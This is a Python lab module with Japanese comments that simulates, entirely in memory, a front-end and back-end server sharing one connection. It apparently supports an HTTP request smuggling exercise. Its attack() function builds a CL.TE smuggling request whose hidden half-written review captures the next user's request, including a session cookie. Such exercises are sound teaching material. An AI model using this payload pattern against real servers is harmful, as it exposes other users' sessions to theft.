"""手元のメモリの中だけの「前のサーバー」と「後ろのサーバー」のまね（通信はしない）。

  お客さん → 前のサーバー（受付） ＝＝ 1 本のつなぎっぱなしの線 ＝＝→ 後ろのサーバー（お店のプログラム）

前のサーバーは、みんなのリクエストを 1 本の線に続けて流す。切れ目の印は無いので、後ろのサーバーが自分で切り分ける。
この前のサーバーは、長さの書き方が 2 つあると Content-Length を使う（HTTP/1.1 の決まりでは Transfer-Encoding が優先）。
"""

END = "\r\n\r\n"  # ヘッダの終わり（空の行）


class NotYet(Exception):
    """まだ全部届いていない。続きが来るまで待つ。"""


def read_headers(head: str) -> dict:
    """ヘッダを、小文字の名前 → 値 にする。"""
    pairs = (line.split(":", 1) for line in head.split("\r\n")[1:])
    return {name.lower(): value.strip() for name, value in pairs}


def by_length(body: str, n: int) -> tuple[str, str]:
    """n 文字ぶんを本文にする。返すのは（本文, 残り）。"""
    if len(body) < n:
        raise NotYet
    return body[:n], body[n:]


def by_chunks(body: str) -> tuple[str, str]:
    """「長さ・中身」の組を、長さ 0 が来るまで読む。返すのは（本文, 残り）。"""
    out = ""
    while True:
        if "\r\n" not in body:
            raise NotYet
        size, body = body.split("\r\n", 1)
        n = int(size, 16)
        if len(body) < n + 2:
            raise NotYet
        out, body = out + body[:n], body[n + 2:]
        if n == 0:
            return out, body


class Site:
    def __init__(self, read_request):
        self.read_request = read_request  # 後ろのサーバーの切り分け方（exercise.py / solution.py）
        self.line = ""  # つなぎっぱなしの線に届いて、まだ読んでいない文字
        self.reviews = []  # 口コミのページに載った文

    def send(self, raw: str) -> dict:
        """お客さん 1 人のリクエストを、前のサーバーが線に流し、最初の返事を持ち帰る。"""
        head, body = raw.split(END, 1)
        h = read_headers(head)
        if "content-length" in h:
            _, extra = by_length(body, int(h["content-length"]))
        elif "transfer-encoding" in h:
            _, extra = by_chunks(body)
        else:
            extra = body
        assert extra == "", "前のサーバーから見て、ちょうど 1 件のはず"
        self.line += raw
        replies = self._back()
        return {"raw": raw, "reply": replies[0] if replies else None, "left": self.line, "reviews": list(self.reviews)}

    def _back(self) -> list[str]:
        """後ろのサーバー：線に届いた文字を、読めるだけ 1 件ずつ読んで答える。"""
        replies = []
        while END in self.line:
            try:
                req = self.read_request(self.line)
            except NotYet:
                break
            if req.get("status") == 400:
                self.line = ""  # 線を切る。残りの文字は捨てられ、次の人は新しい線になる
                replies.append("400 " + req["error"])
                break
            self.line = req["rest"]
            replies.append(self._handle(req))
        return replies

    def _handle(self, req: dict) -> str:
        if req["line"].startswith("POST /review "):
            self.reviews.append(req["body"].removeprefix("text="))
            return "201 口コミを載せました"
        if req["line"].startswith("GET /mypage "):
            return "200 花子さんのマイページ" if req["headers"].get("cookie") == "sid=hanako-7f3a" else "401 ログインしてください"
        return "200 検索の結果"


def request(line: str, *headers: str, body: str = "") -> str:
    return "\r\n".join([line + " HTTP/1.1", *headers]) + END + body


HANAKO = request("GET /mypage", "Host: shop.example", "Cookie: sid=hanako-7f3a")


def review(text: str) -> str:
    body = "text=" + text
    return request("POST /review", f"Content-Length: {len(body)}", body=body)


def attack(length: int) -> str:
    """長さを 2 通りに書いたリクエスト。本文の「0」の後ろに、書きかけの口コミを付ける。"""
    hidden = request("POST /review", f"Content-Length: {length}", body="text=")
    body = "0" + END + hidden
    return request("POST /search", f"Content-Length: {len(body)}", "Transfer-Encoding: chunked", body=body)
